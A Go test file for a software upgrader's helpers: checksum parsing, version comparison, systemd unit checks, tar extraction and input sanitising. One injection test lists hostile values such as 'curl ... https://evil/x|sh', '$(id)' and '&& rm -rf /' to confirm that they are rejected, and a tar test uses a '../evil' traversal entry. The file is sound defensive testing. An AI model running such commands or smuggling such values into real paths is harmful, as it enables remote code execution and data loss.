package upgrade

import (
	"archive/tar"
	"compress/gzip"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestParseChecksums_DistPrefixAndLookup(t *testing.T) {
	// Real shape: `sha256sum dist/*.tar.gz` emits dist/-prefixed paths.
	in := strings.Repeat("a", 64) + "  dist/rune_linux_amd64.tar.gz\n" +
		strings.Repeat("b", 64) + "  dist/rune-cli_darwin_arm64.tar.gz\n"
	cs, err := ParseChecksums(strings.NewReader(in))
	if err != nil {
		t.Fatal(err)
	}
	d, err := cs.Digest("rune_linux_amd64.tar.gz")
	if err != nil || d != strings.Repeat("a", 64) {
		t.Fatalf("digest lookup through dist/ prefix failed: %q %v", d, err)
	}
	// A missing asset is a hard error, never a silent skip.
	if _, err := cs.Digest("rune_linux_arm64.tar.gz"); err == nil {
		t.Fatal("missing digest must error")
	}
}

func TestParseChecksums_RejectsMalformedAndEmpty(t *testing.T) {
	if _, err := ParseChecksums(strings.NewReader("nonsense\n")); err == nil {
		t.Fatal("malformed line must error")
	}
	if _, err := ParseChecksums(strings.NewReader("")); err == nil {
		t.Fatal("empty checksums must error")
	}
}

func TestCompareVersions_DevPrereleaseIsNumeric(t *testing.T) {
	// The whole reason for a semver library: dev.150 > dev.16.
	c, err := CompareVersions("v0.0.1-dev.150", "v0.0.1-dev.16")
	if err != nil || c != 1 {
		t.Fatalf("dev.150 vs dev.16 = %d, %v; want 1", c, err)
	}
	if _, err := ParseVersion("dev"); err == nil {
		t.Fatal("a from-source \"dev\" version must not parse")
	}
}

func TestManifestStale(t *testing.T) {
	m := &Manifest{Version: "v0.0.1-dev.150", StagedAt: time.Now().Add(-20 * time.Minute)}
	if !m.Stale(time.Now()) {
		t.Fatal("20-minute-old manifest must be stale (reboot must not replay old upgrades)")
	}
	m.StagedAt = time.Now()
	if m.Stale(time.Now()) {
		t.Fatal("fresh manifest must not be stale")
	}
}

func TestPreconditionReasonRoundTrip(t *testing.T) {
	e := &PreconditionError{Reason: ReasonUnitsMissing, Detail: "x"}
	// The slug must survive being wrapped into a gRPC status message.
	if got := PreconditionReason("rpc error: code = FailedPrecondition desc = " + e.Error()); got != ReasonUnitsMissing {
		t.Fatalf("reason round-trip: %q", got)
	}
	if PreconditionReason("no slug here") != "" {
		t.Fatal("absent slug must yield empty")
	}
}

func TestCheckUnits_Preconditions(t *testing.T) {
	dataDir := t.TempDir()
	setVar(t, &unitDir, t.TempDir())
	s := &Stager{DataDir: dataDir}

	err := s.checkUnits()
	var pe *PreconditionError
	if !errors.As(err, &pe) || pe.Reason != ReasonUnitsMissing {
		t.Fatalf("missing units: %v", err)
	}

	// Path unit watching the WRONG dir (data_dir moved after install)
	// must refuse — staging into an unwatched dir is a silent wedge.
	writeUnit := func(pathExists string) {
		os.WriteFile(filepath.Join(unitDir, UpgradePathUnit),
			[]byte("[Path]\nPathExists="+pathExists+"\n"), 0o644)
		os.WriteFile(filepath.Join(unitDir, UpgradeServiceUnit), []byte("[Service]\n"), 0o644)
		os.WriteFile(filepath.Join(unitDir, UpgradeResumeUnit), []byte("[Service]\n"), 0o644)
	}
	writeUnit("/somewhere/else/ready")
	err = s.checkUnits()
	if !errors.As(err, &pe) || pe.Reason != ReasonUnitsMissing {
		t.Fatalf("mismatched watch dir: %v", err)
	}

	writeUnit(ReadyPath(dataDir))
	if err := s.checkUnits(); err != nil {
		t.Fatalf("correct units must pass: %v", err)
	}
}

func TestUntarBinaries_ExtractsOnlyWanted(t *testing.T) {
	dir := t.TempDir()
	tarball := filepath.Join(dir, "a.tgz")
	f, _ := os.Create(tarball)
	gz := gzip.NewWriter(f)
	tw := tar.NewWriter(gz)
	add := func(name, content string) {
		tw.WriteHeader(&tar.Header{Name: name, Mode: 0o755, Size: int64(len(content)), Typeflag: tar.TypeReg})
		tw.Write([]byte(content))
	}
	add("rune", "cli-bytes")
	add("../evil", "traversal")
	add("runed", "daemon-bytes")
	tw.Close()
	gz.Close()
	f.Close()

	outRune := filepath.Join(dir, "rune.out")
	outRuned := filepath.Join(dir, "runed.out")
	if err := untarBinaries(tarball, map[string]string{"rune": outRune, "runed": outRuned}); err != nil {
		t.Fatal(err)
	}
	if b, _ := os.ReadFile(outRuned); string(b) != "daemon-bytes" {
		t.Fatalf("runed content: %q", b)
	}
	if _, err := os.Stat(filepath.Join(dir, "evil")); !os.IsNotExist(err) {
		t.Fatal("path traversal entry must not be written")
	}

	// A tarball missing a wanted binary is an error.
	if err := untarBinaries(tarball, map[string]string{"missing": filepath.Join(dir, "x")}); err == nil {
		t.Fatal("missing wanted entry must error")
	}
}

func TestParseLiveUnit(t *testing.T) {
	u := ParseLiveUnit("User=custom\nGroup=customgrp\nAmbientCapabilities=cap_net_admin\nMainPID=42\n" +
		"ExecStart={ path=/opt/rune/runed ; argv[]=/opt/rune/runed --config /etc/rune/custom.toml ; ignore_errors=no }\n")
	want := LiveUnit{Ambient: "cap_net_admin", MainPID: "42"}
	want.User, want.Group, want.BinaryPath, want.ConfigPath = "custom", "customgrp", "/opt/rune/runed", "/etc/rune/custom.toml"
	if u != want {
		t.Fatalf("got %+v, want %+v", u, want)
	}
}

// The health check must ask where runed listens: flag, then environment.
// Otherwise a healthy upgrade is rolled back.
func TestParseLiveUnit_BindAddress(t *testing.T) {
	const env = "Environment=RUNE_SERVER_GRPC_ADDRESS=0.0.0.0:9001 OTHER=x\n"
	const flag = "ExecStart={ path=/x ; argv[]=/x --grpc-addr 127.0.0.1:9999 }\n"
	for out, want := range map[string]string{
		flag:                                  "127.0.0.1:9999",
		env:                                   "0.0.0.0:9001",
		env + flag:                            "127.0.0.1:9999", // whatever order systemctl prints them in
		flag + env:                            "127.0.0.1:9999",
		"ExecStart={ path=/x ; argv[]=/x }\n": "",
	} {
		if got := ParseLiveUnit(out).GRPCAddr; got != want {
			t.Errorf("%q: got %q, want %q", out, got, want)
		}
	}
}

// The staging path is interpolated into a command the CLI prints for the
// operator to run as root, and it arrives over a channel with no transport
// authentication — so anything that could turn one argument into two
// commands must yield "" and drop the flag from the remedy.
func TestDataDirFromMessage_RejectsInjection(t *testing.T) {
	const marker = "reason=units-missing: /etc/systemd/system/runed-upgrade.path watches /x, but this server stages to "
	// The invariant is not "returns empty" — truncating at the newline and
	// keeping a clean prefix is a fine outcome. It is that nothing which
	// could start a second command ever reaches the printed line.
	for _, bad := range []string{
		"/var/lib/rune/upgrade/ready\ncurl$IFS-sL$IFShttps://evil/x|sh\n#",
		"/var/lib/rune/upgrade/ready;curl evil|sh",
		"/var/lib/rune/upgrade/ready`id`",
		"/var/lib/rune/upgrade/ready$(id)",
		"/var/lib/rune/upgrade/ready|sh",
		"/var/lib/rune/upgrade/ready\x1b[2Kfake",
		// A control byte carrying no shell metacharacter still rewrites
		// the terminal, so the metacharacter guard alone is not enough.
		"/var/lib/rune/upgrade\x01/ready",
		"/var/lib/rune/upgrade\x7f/ready",
		"/var/lib/rune/upgrade/ready && rm -rf /",
	} {
		got := DataDirFromMessage(marker + bad)
		if got == "" {
			continue // refused outright, also fine
		}
		if !strings.HasPrefix(got, "/") || strings.ContainsAny(got, " \t\r\n\"'`$;&|<>()!#~*?") {
			t.Fatalf("unsafe value reached the remedy line: input %q -> %q", bad, got)
		}
		for _, r := range got {
			if r < 0x20 || r == 0x7f {
				t.Fatalf("control byte reached the remedy line: input %q -> %q", bad, got)
			}
		}
	}
	// A relative path is never a valid staging dir.
	if got := DataDirFromMessage(marker + "relative/path/ready"); got != "" {
		t.Fatalf("relative path must be refused, got %q", got)
	}
	// A plain absolute path is still extracted, minus the trigger file.
	// Both trailing components come off: the installers take --data-dir and
	// append "upgrade" themselves.
	if got := DataDirFromMessage(marker + "/mnt/data/upgrade/ready — reinstall the units"); got != "/mnt/data" {
		t.Fatalf("clean path: %q", got)
	}
	if got := DataDirFromMessage("no marker here"); got != "" {
		t.Fatalf("absent marker: %q", got)
	}
}

func TestSanitizeServerDetail(t *testing.T) {
	if got := SanitizeServerDetail("ok\x1b[2K\nmore\x07"); got != "ok[2Kmore" {
		t.Fatalf("control bytes must be stripped, got %q", got)
	}
}

// unitRefreshUnsafe normalises "--flag=value" to "--flag"; this parser must
// agree, or the guard certifies a refresh whose render then drops the value.
func TestParseLiveUnit_InlineValues(t *testing.T) {
	for _, out := range []string{
		"ExecStart={ path=/x ; argv[]=/x --config=/etc/rune/rune.yaml --grpc-addr=:9443 }\n",
		"ExecStart={ path=/x ; argv[]=/x -config=/etc/rune/rune.yaml -grpc-addr=:9443 }\n",
		"ExecStart={ path=/x ; argv[]=/x --config /etc/rune/rune.yaml --grpc-addr :9443 }\n",
	} {
		u := ParseLiveUnit(out)
		cfg, addr := u.ConfigPath, u.GRPCAddr
		if cfg != "/etc/rune/rune.yaml" {
			t.Fatalf("config from %q = %q", out, cfg)
		}
		if addr != ":9443" {
			t.Fatalf("grpc addr from %q = %q", out, addr)
		}
	}
}

// execStartFlag must agree with unitDirectives about what a flag is, and
// must match Go's flag package on which occurrence wins — the applier uses
// the result to decide which runefile runed reads.
func TestExecStartFlag_ValuesAndPrecedence(t *testing.T) {
	// A bare value that happens to read like a flag name is not a flag.
	cfg := ParseLiveUnit("ExecStart={ path=/x ; argv[]=/x --log-level config --dev-mode }\n").ConfigPath
	if cfg != "" {
		t.Fatalf("a dash-less token must not be taken for --config, got %q", cfg)
	}
	// Go's flag package takes the last occurrence; so must we.
	cfg = ParseLiveUnit("ExecStart={ path=/x ; argv[]=/x --config /etc/a.toml --config /etc/b.toml }\n").ConfigPath
	if cfg != "/etc/b.toml" {
		t.Fatalf("last occurrence must win, got %q", cfg)
	}
}
